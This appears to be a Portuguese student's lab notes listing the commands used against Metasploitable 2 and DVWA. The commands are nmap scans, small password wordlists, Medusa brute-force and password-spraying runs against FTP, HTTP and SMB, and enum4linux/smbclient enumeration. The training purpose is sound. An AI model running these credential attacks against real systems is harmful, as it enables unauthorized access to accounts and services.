# Comandos utilizados durante a prática

Organizei aqui os principais comandos que executei no Kali Linux. Coloquei uma explicação curta para lembrar a função de cada um.

## 1. Nmap — reconhecimento

```bash
nmap -sV 192.168.56.4
nmap -sV -p 21,22,80,445,139 192.168.56.4/24
nmap -sV -p 21,22,80,445,139 192.168.56.3/24
nmap -sV -n -p 21,22,80,139,445 192.168.56.0/24
nmap -sV -n -p 21,22,80,139,445 192.168.56.3
```

- `-sV`: tenta identificar as versões dos serviços.
- `-p`: escolhe as portas que serão verificadas.
- `-n`: desativa a resolução DNS.
- `192.168.56.0/24`: verifica a rede inteira.
- `192.168.56.3`: verifica somente o Metasploitable 2.

Durante os testes também apareceu um comando com `-p -n` e uma lista de portas com espaço depois da vírgula. A forma corrigida está nos exemplos acima.

## 2. Criação das listas

```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
```

Esses comandos criam arquivos de texto com usuários e senhas fictícias para os testes do laboratório.

## 3. FTP — Medusa

```bash
medusa -h 192.168.56.3 -U users.txt -P pass.txt -M ftp -t 6
```

Esse comando direciona o Medusa ao serviço FTP do Metasploitable 2, utilizando os arquivos de usuários e senhas criados anteriormente.

## 4. DVWA — tentativa HTTP registrada

A linha abaixo foi a tentativa que ficou no histórico, mas precisa ser ajustada/validada antes de ser apresentada como comando funcional:

```text
medusa -h 192.168.56.3 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6
```

Não copie essa linha como resultado confirmado. A sintaxe dos parâmetros do módulo HTTP deve ser conferida na ajuda da versão instalada do Medusa e comparada com o formulário do DVWA.

## 5. SMB — Medusa

```bash
medusa -h 192.168.56.3 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

O módulo `smbnt` foi selecionado para o teste de autenticação SMB. O resultado deve ser documentado conforme a saída apresentada no terminal.

## 6. Enumeração SMB

```bash
enum4linux -a 192.168.56.3 | tee enum4_output.txt
less enum4_output.txt
smbclient -L //192.168.56.3 -U msfadmin
```

- `enum4linux -a`: tenta coletar informações SMB/NetBIOS.
- `tee`: mostra a saída e também salva no arquivo.
- `less`: abre o arquivo para leitura.
- `smbclient -L`: lista os compartilhamentos SMB disponíveis para a conta informada.

No histórico, `msbclient` apareceu como erro de digitação. O comando correto é `smbclient`.

## 7. Outros comandos utilizados

```bash
ftp 192.168.56.3
ip a
ls
poweroff
```

- `ftp`: abre o cliente FTP para conexão manual.
- `ip a`: mostra as interfaces e os endereços IP.
- `ls`: lista os arquivos do diretório atual.
- `poweroff`: desliga a máquina virtual.

## 8. Observação

Os comandos foram organizados a partir do histórico compartilhado durante a prática. Para a entrega, mantenha somente os comandos que realmente executou e anexe a saída correspondente quando ela estiver disponível.
